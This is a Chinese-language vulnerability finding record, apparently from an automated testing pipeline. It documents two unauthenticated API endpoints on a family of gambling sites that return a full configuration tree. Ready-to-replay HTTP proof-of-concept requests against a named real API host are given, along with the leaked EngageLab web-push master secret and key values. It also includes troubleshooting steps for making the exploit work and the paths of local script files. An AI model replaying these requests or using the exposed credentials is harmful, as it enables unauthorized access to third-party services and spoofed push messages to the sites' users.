# 同族博彩站群 /hall/api/lobby 免签配置接口零凭据下发第三方推送主密钥（engageLabWebPush.webMasterSecret/webKey）

## 一句话结论
`/hall/api/lobby/webapi/optimizationV2/site/config` 与 `/hall/api/lobby/injectedDataConfig` 两条 GET 接口完全免签免登录（无 sign 头、无 token 头、无 cookie），零凭据返回全站前端配置树；其中 `engageLabWebPush.webMasterSecret` / `webKey` 是第三方推送服务（EngageLab）REST API 的主凭证字段，被当作普通前端配置项随响应整体下发，未按凭证分级脱敏。

## 前置条件
- 无任何账号 / 签名 / 会话（完全零凭据）。
- 直连目标 API 域名（python `requests trust_env=False` 或 curl `--noproxy '*'`，勿走环境代理）。
- 需知道目标 siteCode 与主站 domain（公开面可取得）。观测目标：API 域名 houd87jiasu43.adkjlove.com，siteCode=1565，请求头 domain=87432530.vip（task#154 主站 8743.n87439365.vip 的验证环节）。

## 一发判定 PoC（GET，无 token / 无 sign / 无 cookie）
```http
GET /hall/api/lobby/webapi/optimizationV2/site/config HTTP/1.1
Host: houd87jiasu43.adkjlove.com
siteCode: 1565
domain: 87432530.vip
platformType: 5
currency: CNY
language: zh-CN
timestamp: 1794186606
nonce: <随机uuid>
```
→ HTTP/1.1 200，Content-Length 12844
```json
{"version":"v2.12.0","time":1794186606,"msg":"success","data":{
  "...":"...",
  "engageLabWebPush":{"webMasterSecret":"f3906ecceb3e6a218e5b59cc","webKey":"21b02327822e3e2f338207e0"},
  "channelGlobalConfig":{"...":"..."},
  "sysLoadingBackdrop":{"...":"..."},
  "layoutDesign":{"...":"..."}
}}
```

## 二次复现（同族另一条独立 action，同值）
```http
GET /hall/api/lobby/injectedDataConfig HTTP/1.1
Host: houd87jiasu43.adkjlove.com
siteCode: 1565
domain: 87432530.vip
platformType: 5
```
→ HTTP/1.1 200，31328B；同一对 webMasterSecret/webKey 逐字符一致 ⇒ 排除随机噪声 / 占位符 / 单次偶发。

## 交叉验证（排除伪造 200 与网关默认页）
1. 同路径 `POST {}`（Content-Type: application/json，同头族）→ 200/89B `{"code":119990000,"msg":"System error","data":null,"version":"v2.12.0"}` —— 同 handler 真实存在且 GET/POST 行为分离，非统一拦截层。
2. T0 裸 POST（无 siteCode/domain 头）→ 125B `{"err_code":41000,"msg":"Failed to obtain server"}` —— 与接口存在性无关的站点门，佐证 200 是业务层响应。
3. 随机不存在路径 `GET /hall/api/backstage/i26452notexist` → 404/9B `Not Found`（网关未挂载档）—— 与 200/12844B 业务档分离。
4. 响应头 `X-Env-Go-Biz-*` 段位显示进入业务层（同族已验）。

## 泄露字段判读
| 字段 | 观测值（2026-11-09，可能已轮换） | 判读 |
|---|---|---|
| engageLabWebPush.webMasterSecret | f3906ecceb3e6a218e5b59cc（24位） | 第三方 Web Push 服务（EngageLab）REST API 主凭证 |
| engageLabWebPush.webKey | 21b02327822e3e2f338207e0（24位） | 同上，成对下发 |

字段命名与 EngageLab REST API 凭证规范一致（webMasterSecret/webKey），属第三方推送平台主密钥，非本站会话 token 或数据库密钥。⚠️ 观测值仅作核对/判定证据，勿据此对第三方平台发起任何真实调用。

## 影响
1. 零凭据任意访客可读取第三方推送平台主密钥 → 可冒充站点身份向已订阅用户浏览器推送任意消息（凭证泄露 → 第三方服务冒用）。
2. 同响应下发全站前端配置（12844B / 31328B：登录图、排版 layoutDesign、渠道全局配置 channelGlobalConfig 等）→ 支持任意未认证访客完整还原站点前端行为。
3. 泄露本质：管理员配置的第三方服务凭证被并入公开配置树整体下发，未做凭证/配置分级脱敏。

## 与已有条目的关系（查重说明）
kb#588（task#152，siteCode 3531）已记录同族 `/hall/api/lobby/injectedDataConfig` 零凭据可读（40278B 运营配置）与 getSysInfo currency 闸。本条差异：① 新端点 `webapi/optimizationV2/site/config`；② 泄露物从「运营配置」升级为「第三方服务主密钥」；③ siteCode 1565 独立复现。非重复条目。

## 失败时常见原因
- 打到主站前端域名而非 API 域名 → SPA 404（同族经验：`/hall/api/*` 必须打真网关域名）。
- 缺 siteCode 头 → 200/125B err_code=41000（注意也是 HTTP 200，别被状态码骗）。
- 200 但 engageLabWebPush 值为空或不同 → 站点已脱敏/轮换，本条相应失效（见证伪条件）。
- 走了环境代理 → 超时/000，需 `--noproxy '*'` / `trust_env=False`。

## 证伪条件
- 重放该 GET 不再返回含 engageLabWebPush.webMasterSecret 的 200 响应，或字段值与本条记录不一致（轮换）→ 相应失效。
- 若 webMasterSecret/webKey 实际为前端展示用公开 siteKey（与 EngageLab 公开规范不符）→ 严重级需降档。

## 出处
task#154 / finding_id=563（finding_checks.verdict=verified，findings.status=confirmed）；ARTEX 执行节点 python3 requests 直连（trust_env=False），2026-11-09 UTC；脚本与逐发回显落盘 /root/artex/data/tasks/154/lobbyconfig/{p1_post_enum.py,p1_post_enum.json,p1_post_enum_classified.json,p1_classify.py,p2_matrix.py,p2_matrix.json,candidates_lobby.txt,guest.json}，可逐字重放。